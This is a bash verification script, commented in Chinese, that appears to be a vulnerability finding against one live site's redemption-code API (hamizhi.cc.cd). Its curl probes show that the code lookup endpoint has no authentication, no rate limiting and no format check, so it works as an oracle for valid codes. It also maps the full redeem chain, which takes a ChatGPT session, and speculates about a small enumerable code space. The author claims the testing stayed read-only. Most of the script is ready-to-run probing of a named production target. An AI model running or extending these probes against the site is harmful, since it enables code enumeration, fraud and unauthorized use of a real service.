#!/usr/bin/env bash
# hamizhi.cc.cd /api/cdk/* 零鉴权兑换凭证存在性预言机 —— 可复现校验脚本
# 前置：目标 HTTPS 可达（Cloudflare 前置，对本接口无额外人机校验）；零账号 / 零 Cookie / 零 Token / 零 Referer
# 纪律：全程只读 —— 不提交真实兑换凭证、不调用 redeem、不批量枚举
# 通道铁律：必须 --noproxy '*' 直连；走平台/企业 mitm 代理会改写响应或 TLS EOF，是本类目标最常见的假阴性来源
set -u
H='https://hamizhi.cc.cd'
C=(--noproxy '*' -k -sS -m 20)
J='Content-Type: application/json'

echo '== P0 阴性基线：空体走参数校验，未查库 =='
curl "${C[@]}" -X POST "$H/api/cdk/preview" -H "$J" -d '{}' \
     -w '\n[%{http_code} %{size_download}B]\n'
# 期望 400 / 69B / {"code":400,"error_code":"invalid_cdk","msg":"请输入完整兑换凭证"}
# 变体 {"code":" "}（trim 后空）与 {} 逐字节相同（md5 8af7db6beed42674d76875172e23016c）

echo '== P1 主判据：任意非空 code 即进兑换凭证库 =='
curl "${C[@]}" -X POST "$H/api/cdk/preview" -H "$J" -d '{"code":"AAAAAAAAAAAAAAAA"}' \
     -w '\n[%{http_code} %{size_download}B]\n'
# 期望 400 / 68B / {"code":400,"error_code":"not_found","msg":"CDK 无效或不可用"}
# md5 6ac0efda356d8cb83d5cf1a8fe62a80a

echo '== P2 无格式门槛：单字符与长串逐字节同一 =='
curl "${C[@]}" -X POST "$H/api/cdk/preview" -H "$J" -d '{"code":"a"}'                  -o p2a.body -w '[%{http_code} %{size_download}B]\n'
curl "${C[@]}" -X POST "$H/api/cdk/preview" -H "$J" -d '{"code":"ZZZZ-ZZZZ-ZZZZ-9999"}' -o p2b.body -w '[%{http_code} %{size_download}B]\n'
md5sum p2a.body p2b.body
# 两行 md5 必须一致 → 无长度/字符集正则；命中真实凭证时返回 {"code":0,"data":{"redemption_token":...,"plan":...}}

echo '== P3 无频次约束：4 连发（间隔 1.2s）=='
for i in 1 2 3 4; do
  curl "${C[@]}" -D "hdr.$i" -X POST "$H/api/cdk/preview" -H "$J" -d "{\"code\":\"RATEPROBE$i\"}" \
       -o "body.$i" -w "probe$i %{http_code} %{size_download}B %{time_total}s\n"
  sleep 1.2
done
grep -hiE 'ratelimit|retry-after|x-rate' hdr.* || echo 'NO-RATELIMIT-HEADER'
# 期望：4/4 均 400/68B/not_found；无 429、无 ratelimit 头、无验证码

echo '== P4 整条核销链零鉴权：空体 POST 全部落业务参数校验层 =='
for p in preview preflight redeem result; do
  curl "${C[@]}" -X POST "$H/api/cdk/$p" -H "$J" -d '{}' -w "  <- /$p [%{http_code} %{size_download}B]\n"
done
# preview   400/69B   invalid_cdk               请输入完整兑换凭证
# preflight 400/98B   missing_credential        请输入兑换码对应的 ChatGPT Session
# redeem    400/101B  missing_redeem_parameters 兑换参数不完整，请重新开始
# result    400/74B   missing_token             缺少兑换查询凭证
# 四条 GET 均 405/0B；四条均非 401/403/404 ⇒ 全链路无鉴权中间件

echo '== P5 决定性对照：同构建的姊妹站未挂载该路由 =='
curl "${C[@]}" -X POST https://hmizh.com/api/cdk/preview -H "$J" \
     -d '{"code":"AAAAAAAAAAAAAAAA"}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 404 / 548B / text/html "<html><head><title>404 Not Found</title>…nginx"
# 同份前端构建（chunk hash 一致）但只有 hamizhi.cc.cd 挂载 /api/cdk/* 后端
# ⇒ 这是该域独有的生产核销面，不是通用演示组件

# ───────────────────────────── 前端契约（离线，不额外发包）─────────────────────────────
# 来源：/_next/static/chunks/app/redeem/page-4bf6c370acaa3425.js（200 / 23715B）
# 统一请求封装：fetch(url,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(body),cache:"no-store"})
#               非 2xx 或 code!==0 抛 Error(msg)
# 四步链：
#   g("/api/cdk/preview",  {code: code.trim()})                                   → data.redemption_token / data.plan
#   g("/api/cdk/preflight",{redemptionToken, session: session.trim()})            → data.preflight_token / data.email / data.currentPlan
#                                                                                   异常分支 plan_flow="subscription_recovery_required"
#   g("/api/cdk/redeem",   {redemptionToken, preflightToken, clientRequestId:"redeem-"+uuid}) → data.order.order_id
#   g("/api/cdk/result",   {redemptionToken})                                     → data.order.status
# 状态轮询：40 轮 × 3s；中间态 queued / awaiting_card / funding_pending / dispatching / running
#           / requires_action / pending / plus_paid；终态 completed；异常终态 review
# 全 7 个 chunk grep supabase / eyJ / service_role / apiKey 命中数均为 0（无硬编码云凭据）

# ───────────────────────────── 危害与边界 ─────────────────────────────
# 危害：preview 是兑换凭证库唯一对外查询通道且零身份；无格式门槛 ⇒ 任意字符串可作探针；
#       无频控 ⇒ 可自动化。前端硬编码 dev code "hmz469829" 暗示命名形如 hmz+6 位数字
#       （若成立空间仅 10^6），本轮未做任何枚举，仅作为移交线索。
# 边界：本轮零写 —— 未提交真实凭证、未调用 redeem（空体也只到 400 参数校验）、未建单、未核销、未枚举。
#       上报的是「零鉴权 + 无限速 + 无格式门槛的存在性预言机」这一已实测事实，不是「已枚举出有效凭证」。
# 证伪条件：
#   - 若 {"code":"a"} 与 {"code":""} 返回同一 error_code/md5 ⇒ 无格式门槛不成立
#   - 若 4 连发内出现 429 或 ratelimit 头 ⇒ 无限速不成立
#   - 若 /api/cdk/preview 返回 404 或 401/403 ⇒ 零鉴权可达不成立
# 常见失败原因：走代理导致响应被改写/TLS EOF（改 --noproxy '*'）；打错 Host 落到姊妹站（404 nginx）；
#   命中 Cloudflare 挑战页（检查 content-type 是否 application/json）。

# ═════════════════════ 合并补充（finding 4042 第二轮独立复核）═════════════════════
# 一、确定性复核（排除随机桩）：同一 payload 连打 2 发逐字节相同
#   {"code":"AAAAAAAAAAAAAAAA"} ×2 → 400/68B md5 6ac0efda356d8cb83d5cf1a8fe62a80a（两次一致）
#   {}                         ×2 → 400/69B md5 8af7db6beed42674d76875172e23016c（两次一致）
# 二、两档判据的输入归类（实测）
#   69B invalid_cdk 档（未查库）：{} / {"code":""} / {"code":" "} / {"codex":"a"}（字段名错也不查）
#   68B not_found  档（已查库）：{"code":"a"} / {"code":"hmz000000"} / {"code":"ZZZZ-ZZZZ-ZZZZ-9999"}
#                               / {"code":"AAAAAAAAAAAAAAAA"} / {"code":"hmz469829"}
#   ⇒ 长度、字符集、前缀（hmz/ZZZZ-）均无门槛，1 字符即穿透到库查询层
# 三、频控：跨全部 22 发响应头 grep -i 'ratelimit|retry-after|x-rate' 零命中；
#   无 429、无验证码、无 Set-Cookie；time_total 0.327/0.296/0.258/0.272s 无递增
# 四、更正：dev code "hmz469829" 是前端 mock，已对后端实测返回 not_found ⇒
#   不能据此推断生产 CDK 格式/长度；码熵本轮未测，能否规模化枚举未知，勿夸大。
# 五、整链差异：四条 GET 均 405/0B，四条 POST 均 4xx 业务参数错误而非 401/403/404
#   ⇒ 鉴权中间件在该路由族整体缺位，redeem 建单只需补齐参数即可到达（本轮未尝试）。